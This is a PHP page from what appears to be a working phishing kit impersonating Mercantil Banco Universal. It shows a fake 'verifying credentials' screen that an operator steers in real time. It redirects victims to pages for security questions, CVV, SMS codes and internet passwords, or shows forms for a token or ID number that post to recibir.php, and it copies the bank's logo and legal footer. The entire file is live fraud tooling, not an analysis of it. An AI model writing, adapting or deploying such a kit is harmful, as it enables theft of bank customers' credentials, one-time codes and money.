<?php
require __DIR__ . '/lib.php';

$sid = isset($_GET['sid']) ? $_GET['sid'] : (isset($_COOKIE['sid']) ? $_COOKIE['sid'] : '');
if ($sid !== '') setcookie('sid', $sid, time() + 7200, '/');

$r = null;
foreach (db_leer() as $x) { if (rec($x, 'id') === $sid) { $r = $x; break; } }

if ($r !== null) {
    db_modificar(function ($db) use ($sid) {
        foreach ($db as $i => $x) {
            if (rec($x, 'id') === $sid) {
                $db[$i]['pag']     = 'carga.php';
                $db[$i]['pres']    = '1';
                $db[$i]['ts_pres'] = date('Y-m-d H:i:s');
            }
        }
        return $db;
    });
}

$accion = $r ? rec($r, 'accion') : '';
$txt    = $r ? rec($r, 'txt') : '';
$espera = ($accion === '' || $accion === 'cargando');

if ($accion === 'preguntas')      { ir('preguntas.php?sid=' . urlencode($sid)); }
if ($accion === 'errorpreguntas') { ir('errorpreguntas.php?sid=' . urlencode($sid)); }
if ($accion === 'cvv')            { ir('cvv.php?sid=' . urlencode($sid)); }
if ($accion === 'errorcvv')       { ir('cvverror.php?sid=' . urlencode($sid)); }
if ($accion === 'errorlogin')     { ir('errorlogin.php?sid=' . urlencode($sid)); }
if ($accion === 'sms')            { ir('codigosms.php?sid=' . urlencode($sid)); }
if ($accion === 'errorsms')       { ir('errorsms.php?sid=' . urlencode($sid)); }
if ($accion === 'banco')          { header('Location: https://www.google.com/'); exit; }
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1, user-scalable=no">
<meta name="robots" content="noindex, follow">
<?php if ($espera) echo '<meta http-equiv="refresh" content="3">'; ?>
<title>Mercantil · Cargando</title>
<link rel="icon" href="favicon.svg" type="image/svg+xml">
<style>
*{box-sizing:border-box}
html,body{margin:0;height:100%;font-family:Arial,sans-serif;background:#fff;overflow:hidden}
.top{background:#004e9b;height:64px;display:flex;align-items:center;padding-left:24px}
.top img{height:42px;width:auto}
.wrap{height:calc(100% - 64px);display:flex;flex-direction:column;align-items:center;justify-content:center;text-align:center;padding:24px}
.spin{width:100px;height:100px;position:relative;border-radius:50%;padding:1px;background:rgba(0,78,155,.06);overflow:hidden}
.spin:before{content:"";position:absolute;top:0;left:0;right:0;bottom:0;border:3px solid transparent;border-top-color:#004e9b;border-radius:50%;animation:g 1.6s cubic-bezier(.17,.49,.96,.76) infinite}
.spin:after{content:"";position:absolute;top:10px;left:10px;right:10px;bottom:10px;border:3px solid transparent;border-top-color:#ff5800;border-radius:50%;animation:g 1.1s linear infinite}
@keyframes g{to{transform:rotate(360deg)}}
h1{font-size:19px;color:#004e9b;margin:28px 0 8px;font-weight:700}
p.sub{font-size:14px;color:#666;margin:0;max-width:420px;line-height:1.4}
.barra{width:260px;height:4px;background:#e6eef5;border-radius:4px;margin-top:26px;overflow:hidden}
.barra span{display:block;height:100%;width:0;background:linear-gradient(90deg,#009fda,#004e9b);animation:c 3s linear infinite}
@keyframes c{0%{width:0}100%{width:100%}}
.caja{background:#fff;border-radius:16px;box-shadow:0 3px 12px #0000001f;padding:28px;max-width:360px;width:100%}
.caja h1{margin-top:0}
.caja label{display:block;font-size:12px;font-weight:700;color:#004e9b;margin:18px 0 2px;text-align:left}
.caja input{width:100%;border:0;border-bottom:1px solid #004e9b;padding:6px 0;font-size:16px;color:#666;outline:none;font-family:Arial}
.btn{margin-top:24px;width:100%;padding:10px;border:0;border-radius:24px;color:#fff;font-size:17px;cursor:pointer;background:linear-gradient(180deg,#009FDA,#004e9b);font-family:Arial}
.err{background:#ffe6e6;border-radius:10px;padding:12px;font-size:13px;color:#666;text-align:center;max-width:340px;margin-top:22px}
.pie{margin-top:22px;font-size:12px;color:#96b5d1}
.pie a{color:#004e9b;font-weight:700;text-decoration:none}
footer{position:fixed;bottom:0;left:0;width:100%;height:40px;display:flex;align-items:center;justify-content:center;background:#eee;font-size:11px;color:#666;text-align:center;padding:0 16px}
</style>
</head>
<body>
<div class="top"><img src="logo.svg" alt="Mercantil"></div>

<div class="wrap">
<?php if ($espera) { ?>
  <div class="spin"></div>
  <h1>Verificando credenciales</h1>
  <p class="sub">Estamos validando tu acceso, no cierres esta ventana.</p>
  <div class="barra"><span></span></div>
<?php } elseif ($accion === 'error_clave') { ?>
  <h1>No pudimos validar tu acceso</h1>
  <div class="err">La clave de internet no es correcta o está bloqueada. Verifícala e intenta de nuevo.</div>
  <p class="pie"><a href="index.html">Volver a iniciar sesión</a></p>
<?php } elseif ($accion === 'mensaje') { ?>
  <div class="caja">
    <h1>Aviso</h1>
    <p class="sub"><?php echo nl2br(h($txt !== '' ? $txt : 'Estamos procesando tu solicitud.')); ?></p>
    <p class="pie"><a href="index.html"><b>Continuar</b></a></p>
  </div>
<?php } else {
  $titulo = 'Ingresa tu clave de internet';
  $ayuda  = 'Vuelve a ingresar tu clave de internet para confirmar la operación.';
  $campo  = 'Clave de internet';
  $extra  = '';
  if ($accion === 'pedir_token') { $titulo = 'Código de seguridad'; $ayuda = 'Enviamos un código de 8 dígitos a tu teléfono registrado. Ingrésalo para continuar.'; $campo = 'Código recibido'; $extra = ' inputmode="numeric" maxlength="8"'; }
  if ($accion === 'pedir_cedula') { $titulo = 'Confirma tu identidad'; $ayuda = 'Por seguridad necesitamos validar tu número de cédula.'; $campo = 'Cédula de identidad'; }
?>
  <div class="caja">
    <h1><?php echo h($titulo); ?></h1>
    <p class="sub"><?php echo h($ayuda); ?></p>
    <form method="post" action="recibir.php">
      <input type="hidden" name="sid" value="<?php echo h($sid); ?>">
      <label><?php echo h($campo); ?></label>
      <input name="dato" required autofocus<?php echo $extra; ?>>
      <button class="btn">Continuar</button>
    </form>
  </div>
<?php } ?>
</div>

<footer>El acceso o uso no autorizado se considera un delito. Derechos protegidos por Mercantil C.A., Banco Universal. RIF: J-00002961-0.</footer>
</body>
</html>